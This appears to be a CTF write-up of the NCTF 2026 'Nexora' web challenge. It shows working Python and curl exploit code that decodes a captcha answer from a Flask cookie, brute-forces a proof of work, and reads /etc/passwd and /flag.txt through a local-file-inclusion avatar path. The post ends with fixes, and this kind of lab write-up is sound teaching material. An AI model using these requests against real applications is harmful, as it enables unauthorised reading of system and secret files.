---
title: "NCTF 2026: Nexora (LFI via profile-photo path)"
description: "The server fetches the profile picture from a path: just give it the path of the flag."
date: 2026-11-30 10:20:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | NCTF 2026 (Togo National CTF) |
| **Category** | Web |
| **Flag** | `NCTF{dcad4d8e30e30fa0a33661bb}` |
| **Solved By** | **5KY11D01** |

---

![Nexora: overview](/assets/img/posts/nctf/nctf-nexora-01-brief.svg){: .shadow .rounded-10 }


### Nexora write-up

Nexora is a small messaging app. Instead of uploading a profile picture file, it asks for a **path** to the image, and the server fetches it. The field is labelled "profile photo **path**", not "URL", which is the hint: a path can be a local file such as `/flag.txt`. The server does not validate the scheme or the allowed directory, giving a **Local File Inclusion (LFI)**. Two obstacles guard the feature: a captcha and a Proof of Work (PoW), both bypassable automatically.

> The instance URL below is per-player and ephemeral.
{: .prompt-info }

#### The API

- `GET /api/captcha` generates a captcha and sets the `session` cookie;
- `POST /api/verify` with `{"answer": "..."}` validates the captcha;
- `GET /api/pow/challenge` returns the PoW challenge;
- `POST /api/avatar` with `{"url": "...", "pow": {...}}` is where the server fetches the "photo". This is the target.

#### Bypassing the captcha

The Flask `session` cookie is `PAYLOAD.TIMESTAMP.SIGNATURE`; the payload is base64 (not encrypted). The developer stored the captcha answer in clear there, so we read it instead of solving it:

```python
import requests, base64, json
s = requests.Session(); s.verify = False
s.get("https://<instance>.t.ctf.tg/api/captcha")
cookie = s.cookies.get("session")
payload = cookie.split(".")[0]; payload += "=" * (-len(payload) % 4)
print(json.loads(base64.urlsafe_b64decode(payload)))
# {'captcha_answer': 7, 'pow_difficulty': 4, ...}
```

#### Solving the PoW

Find a `nonce` such that `sha256("challenge:nonce")` starts with `difficulty` zeros:

```python
import hashlib
def solve_pow(ch, diff):
    n = 0
    while not hashlib.sha256(f"{ch}:{n}".encode()).hexdigest().startswith("0"*diff):
        n += 1
    return n
```

#### LFI, not SSRF

Every network target (`http://localhost`, `http://127.0.0.1:6379`, Docker hostnames, external servers) returned "image not found": the server has no egress. But a **local file path** worked:

```bash
curl -s -b /tmp/c.jar -X POST https://<instance>.t.ctf.tg/api/avatar \
     -H "Content-Type: application/json" \
     --data-binary '{"url":"/etc/passwd","pow":{"challenge":"...","nonce":"12345"}}'
# {"data":"root:x:0:0:root:/root:/bin/bash\n...","ok":true,"type":"text"}
```

When the file is not an image, the app returns its content as text (`type:"text"`). Reading `/flag.txt`:

```bash
curl -s -b /tmp/c.jar -X POST https://<instance>.t.ctf.tg/api/avatar \
     -H "Content-Type: application/json" \
     --data-binary '{"url":"/flag.txt","pow":{"challenge":"...","nonce":"..."}}'
# {"data":"NCTF{dcad4d8e30e30fa0a33661bb}","ok":true,"type":"text"}
```

**Flag:** `NCTF{dcad4d8e30e30fa0a33661bb}`

#### All-in-one exploit (condensed)

```python
import re, json, base64, hashlib, requests, urllib3
urllib3.disable_warnings()

def solve(base, path="/flag.txt"):
    s = requests.Session(); s.verify = False; base = base.rstrip("/")
    # captcha: read the answer from the cookie, then verify
    s.get(f"{base}/api/captcha")
    p = s.cookies.get("session").split(".")[0]; p += "=" * (-len(p) % 4)
    ans = json.loads(base64.urlsafe_b64decode(p))["captcha_answer"]
    s.post(f"{base}/api/verify", json={"answer": str(ans)})
    # pow + read
    d = s.get(f"{base}/api/pow/challenge").json()
    n = 0
    while not hashlib.sha256(f'{d["challenge"]}:{n}'.encode()).hexdigest().startswith("0"*d["difficulty"]):
        n += 1
    r = s.post(f"{base}/api/avatar",
               json={"url": path, "pow": {"challenge": d["challenge"], "nonce": str(n)}})
    data = r.json().get("data", "")
    print(re.search(r"NCTF\{[^}]*\}", data) or data)

solve("https://<instance>.t.ctf.tg")
```

#### The logic and the flaws

The core is a deliberate **URL-versus-path confusion**: the server reads a user-supplied "path" itself and distinguishes neither `https://...` from `/flag.txt`, nor validates scheme or allowed folder, giving an **LFI**. Two secondary flaws: the captcha answer is stored in clear in the Flask cookie (so the captcha is useless), and the PoW only throttles rate (trivially brute-forced).

#### How to fix every flaw

- **LFI / avatar field:** never let the server read a user-supplied path. For an image URL, require `https://` only, forbid local paths and `file:`/`gopher:`/`data:`, resolve and check the destination IP (anti-SSRF), validate the MIME type, and ideally re-encode the image server-side. Confine reads to a dedicated directory.
- **Captcha in the cookie:** keep the expected answer server-side only.
- **PoW:** keep it as rate anti-spam, never as security; real security is input validation.
- **System secrets:** do not leave `/flag.txt` readable by the app account; apply least privilege and isolate the app.


![Nexora: exploit run](/assets/img/posts/nctf/nctf-nexora-02-run.svg){: .shadow .rounded-10 }

---

*Challenge solved by **5KY11D01***
